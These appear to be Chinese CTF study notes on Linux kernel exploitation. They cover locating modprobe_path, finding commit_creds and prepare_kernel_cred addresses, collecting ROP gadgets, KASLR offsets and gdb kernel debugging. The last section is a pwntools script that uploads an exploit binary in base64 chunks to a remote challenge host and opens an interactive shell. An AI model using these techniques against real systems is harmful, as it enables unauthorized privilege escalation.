- 随后查看 __reques_module函数汇编，找到 modprobe_path的引用

```yaml
/ # cat /proc/kallsyms | grep __request
ffffffffbb2aad00 T __request_module
ffffffffbb1afdb8 t __request_module.cold
ffffffffba886e60 T __request_percpu_irq
ffffffffbb2baa30 T __request_region
ffffffffbaee47fc t __request_region.cold
ffffffffba8aa2b0 t __request_resource

pwndbg> x/28i 0xffffffffbb2aad00
   0xffffffffbb2aad00:  push   rbp
   0xffffffffbb2aad01:  mov    rbp,rsp
   0xffffffffbb2aad04:  push   r14
   0xffffffffbb2aad06:  push   r13
   0xffffffffbb2aad08:  push   r12
   0xffffffffbb2aad0a:  mov    r12,rsi
   0xffffffffbb2aad0d:  push   r10
   0xffffffffbb2aad0f:  lea    r10,[rbp+0x10]
   0xffffffffbb2aad13:  push   rbx
   0xffffffffbb2aad14:  mov    r13,r10
   0xffffffffbb2aad17:  mov    ebx,edi
   0xffffffffbb2aad19:  sub    rsp,0xb0
   0xffffffffbb2aad20:  mov    QWORD PTR [rbp-0x48],rdx
   0xffffffffbb2aad24:  mov    QWORD PTR [rbp-0x40],rcx
   0xffffffffbb2aad28:  mov    QWORD PTR [rbp-0x38],r8
   0xffffffffbb2aad2c:  mov    QWORD PTR [rbp-0x30],r9
   0xffffffffbb2aad30:  mov    rax,QWORD PTR gs:0x28
   0xffffffffbb2aad39:  mov    QWORD PTR [rbp-0x60],rax
   0xffffffffbb2aad3d:  xor    eax,eax
   0xffffffffbb2aad3f:  test   dil,dil
   0xffffffffbb2aad42:  jne    0xffffffffbb2aaec8
   0xffffffffbb2aad48:  cmp    BYTE PTR [rip+0x59d711],0x0        # 0xffffffffbb848460
   0xffffffffbb2aad4f:  je     0xffffffffbb2ab024
   0xffffffffbb2aad55:  lea    rax,[rbp-0x58]
   0xffffffffbb2aad59:  lea    rcx,[rbp-0xb0]
   0xffffffffbb2aad60:  mov    rdx,r12
   0xffffffffbb2aad63:  mov    esi,0x38
   0xffffffffbb2aad68:  lea    rdi,[rbp-0x98]

pwndbg> x/s 0xffffffffbb848460
0xffffffffbb848460:     "/sbin/modprobe"
```

那么，总结一下该 技术的使用条件：

- 知道 modprobe_path地址
- 拥有一个任意地址写漏洞，用于修改 modprobe_path内容

## @###阅读情况：大致了解

# 内核调试命令

## 查看保护

```sh
cat /proc/cpuinfo  # 查看所开保护
cat /proc/slabinfo  # 查看内核堆块
```

## 获取 ROP 地址

这块有时 ROPgadget 快，有时 ropper 快，随缘吧

### ROPgadget

使用方法：

```sh
ROPgadget --binary ./vmlinux > _gadget.txt
```

### ropper

使用方法：

```sh
ropper --no-color -f ./vmlinux > gadget.txt
```

## 获取函数地址

```sh
lsmod  # 查看装载驱动，也是获得内核文件加载的基地址
grep prepare_kernel_cred  /proc/kallsyms
grep commit_creds  /proc/kallsyms
```

此处若是开了地址随机化，需要先改启动脚本，使 kaslr 变成 nokaslr，然后获取一个栈地址，将其记录

之后再把 nokaslr 改回 kaslr，运行脚本获得之前所记录地址处对应的新地址，做差，记录这个差值为 stackbase

之后把获得的所有的内核地址都加上这个 stackbase，即差值，才能获得在开启 kaslr 下的真实地址

# gdb-multiarch 调试命令

一般来说用 gdb 就可以，跨平台的话就要用 gdb-multiarch

## 设置架构

在 startvm.sh 脚本上设置好端口后就可以用 gdb-multiarch 来调试了

首先要根据使用的 qemu 来设置系统架构，设置命令为`set architecture 内核系统架构`

架构有很多，我用的是 qemu 3.0.0，是在 Ubuntu 16.04 下自行编译安装的，因为默认版本很老

不过 Ubuntu 18.04 之后的 qemu 都是 3.0.0 以后的版本，所以按需搭配自己喜欢的环境就好

架构一览：

```sh
aarch64                        mips:4400
aarch64:ilp32                  mips:4600
alpha                          mips:4650
alpha:ev4                      mips:5000
alpha:ev5                      mips:5400
alpha:ev6                      mips:5500
arm                            mips:5900
armv2                          mips:6000
armv2a                         mips:7000
armv3                          mips:8000
armv3m                         mips:9000
armv4                          mips:isa32
armv4t                         mips:isa32r2
armv5                          mips:isa32r3
armv5t                         mips:isa32r5
armv5te                        mips:isa32r6
auto                           mips:isa64
ep9312                         mips:isa64r2
hppa1.0                        mips:isa64r3
i386                           mips:isa64r5
i386:intel                     mips:isa64r6
i386:nacl                      mips:loongson_2e
i386:x64-32                    mips:loongson_2f
i386:x64-32:intel              mips:loongson_3a
i386:x64-32:nacl               mips:micromips
i386:x86-64                    mips:mips5
i386:x86-64:intel              mips:octeon
i386:x86-64:nacl               mips:octeon+
i8086                          mips:octeon2
ia64-elf32                     mips:octeon3
ia64-elf64                     mips:sb1
iwmmxt                         mips:xlr
iwmmxt2                        powerpc:403
m32r                           powerpc:601
m32r2                          powerpc:603
m32rx                          powerpc:604
m68k                           powerpc:620
m68k:5200                      powerpc:630
m68k:5206e                     powerpc:7400
m68k:521x                      powerpc:750
m68k:5249                      powerpc:EC603e
m68k:528x                      powerpc:MPC8XX
m68k:5307                      powerpc:a35
m68k:5407                      powerpc:common
m68k:547x                      powerpc:common64
m68k:548x                      powerpc:e500
m68k:68000                     powerpc:e500mc
m68k:68008                     powerpc:e500mc64
m68k:68010                     powerpc:e5500
m68k:68020                     powerpc:e6500
m68k:68030                     powerpc:rs64ii
m68k:68040                     powerpc:rs64iii
m68k:68060                     powerpc:titan
m68k:cfv4e                     powerpc:vle
m68k:cpu32                     rs6000:6000
m68k:fido                      rs6000:rs1
m68k:isa-a                     rs6000:rs2
m68k:isa-a:emac                rs6000:rsc
m68k:isa-a:mac                 s390:31-bit
m68k:isa-a:nodiv               s390:64-bit
m68k:isa-aplus                 sh
m68k:isa-aplus:emac            sh-dsp
m68k:isa-aplus:mac             sh2
m68k:isa-b                     sh2a
m68k:isa-b:emac                sh2a-nofpu
m68k:isa-b:float               sh2a-nofpu-or-sh3-nommu
m68k:isa-b:float:emac          sh2a-nofpu-or-sh4-nommu-nofpu
m68k:isa-b:float:mac           sh2a-or-sh3e
m68k:isa-b:mac                 sh2a-or-sh4
m68k:isa-b:nousp               sh2e
m68k:isa-b:nousp:emac          sh3
m68k:isa-b:nousp:mac           sh3-dsp
m68k:isa-c                     sh3-nommu
m68k:isa-c:emac                sh3e
m68k:isa-c:mac                 sh4
m68k:isa-c:nodiv               sh4-nofpu
m68k:isa-c:nodiv:emac          sh4-nommu-nofpu
m68k:isa-c:nodiv:mac           sh4a
mips                           sh4a-nofpu
mips:10000                     sh4al-dsp
mips:12000                     sh5
mips:14000                     sparc
mips:16                        sparc:sparclet
mips:16000                     sparc:sparclite
mips:3000                      sparc:sparclite_le
mips:3900                      sparc:v8plus
mips:4000                      sparc:v8plusa
mips:4010                      sparc:v8plusb
mips:4100                      sparc:v9
mips:4111                      sparc:v9a
mips:4120                      sparc:v9b
mips:4300                      xscale
```

假使 startvm.sh 上面所写的 qemu 种类是 qemu-system-x86_64

那么就用 i386:x86-64 架构，输入命令如下：

```sh
set architecture i386:x86-64
```

## 连接端口

命令如下：

```sh
target remote localhost:1234
```

## 读取内核文件符号表及内核加载基地址

先用 extract-vmlinux 命令提取 vmlinux 文件，命令如下：

```sh
extract-vmlinux bzImage > vmlinux
```

然后先用 root 用户登录，在里面输入 lsmod 获得模块加载的基地址：

```sh
/home/pwn # $ lsmod
baby 16384 1 - Live 0xffffffffc0000000 (POE)
```

之后启动的时候这么启动：

```sh
gdb-multiarch ./vmlinux -ex "set architecture i386:x86-64" -ex "add-symbol-file ./baby.ko 0xffffffffc0000000" -ex "target remote localhost:2222"
```

# eth0/1

eth0 eth0:1 和eth0.1三者的关系对应于物理网卡、子网卡、虚拟VLAN网卡的关系：
**物理网卡：物理网卡这里指的是服务器上实际的网络接口设备，这里我服务器上双网卡，在系统中看到的2个物理网卡分别对应是eth0和eth1这两个网络接口。**

**子网卡**：子网卡在这里并不是实际上的网络接口设备，但是可以作为网络接口在系统中出现，如eth0:1、eth1:2这种网络接口。它们必须要依赖于物理网卡，虽然可以与物理网卡的网络接口同时在系统中存在并使用不同的IP地址，而且也拥有它们自己的网络接口配置文件。但是当所依赖的物理网卡不启用时（Down状态）这些子网卡也将一同不能工作。

**虚拟VLAN网卡**：这些虚拟VLAN网卡也不是实际上的网络接口设备，也可以作为网络接口在系统中出现，但是与子网卡不同的是，他们没有自己的配置文件。他们只是通过将物理网加入不同的VLAN而生成的VLAN虚拟网卡。如果将一个物理网卡通过vconfig命令添加到多个VLAN当中去的话，就会有多个VLAN虚拟网卡出现，他们的信息以及相关的VLAN信息都是保存在/proc/net/vlan/config这个临时文件中的，而没有独自的配置文件。它们的网络接口名是eth0.1、eth1.2这种名字。

注意：当需要启用VLAN虚拟网卡工作的时候，关联的物理网卡网络接口上必须没有IP地址的配置信息，并且，这些主物理网卡的子网卡也必须不能被启用和必须不能有IP地址配置信息。这个在网上看到的结论根据我的实际测试结果来看是不准确的，物理网卡本身可以绑定IP，并且给本征vlan提供通信网关的功能，但必须是在802.1q下。

# socket

`socket`就是插座 ( 中文翻译成**套接字**有点莫名其妙)，运行在计算机中的两个程序通过socket建立起一个通道，数据在通道中传输。 socket把复杂的TCP/IP协议族隐藏了起来，对程序员来说只要用好socket相关的函数，就可以完成网络通信。

# 管道

​ 管道的实质上就是一个文件系统，然后pipe指令会返回两个文件描述符，一个读一个写，而管道是单向的，就是在输入的时候不能输出，因此通常创建pipe两个管道一个用于输出，一个用于输入，管道分为管道本身（就是一个普通的类似流之类的），和管道数据（处于一个空间）。

​ 在创建子进程的时候，管道本身会被复制，到那时管道数据确实共享的，这样就能实现数据的传输

![image-20240402232429087](./images/02.webp)

# 远程脚本

**pack.sh**

```sh
#!/bin/zsh

gcc \
    ./exp.c \
    -o exp    \
    -masm=intel \
    --static  \
    -g

chmod 777 ./exp

find . | cpio -o --format=newc > ./rootfs.cpio
chmod 777 ./rootfs.cpio
```

**gdbinit**

```sh
file ./vmlinux
target remote 127.0.0.1:1234
c
```

## 远程脚本

为了减小远程exp的体积，使用musl进行静态编译（）

```python
import sys
import os
from pwn import *
import string

context.log_level='debug'

sla = lambda x,y : p.sendlineafter(x,y)
sa =  lambda x,y : p.sendafter(x,y)
ru =  lambda x   : p.recvuntil(x)

p = remote('114.116.233.171', 10006)

def send_cmd(cmd):
    sla('$ ', cmd)

def upload():
    lg = log.progress('Upload')
    with open('exp', 'rb') as f:
        data = f.read()
    encoded = base64.b64encode(data)
    encoded = str(encoded)[2:-1]
    for i in range(0, len(encoded), 300):
        lg.status('%d / %d' % (i, len(encoded)))
        send_cmd('echo -n "%s" >> benc' % (encoded[i:i+300]))
    send_cmd('cat benc | base64 -d > bout')
    send_cmd('chmod +x bout')
    lg.success()

os.system('musl-gcc -w -s -static -o3 exp.c -o exp')
upload()

p.interactive()
```
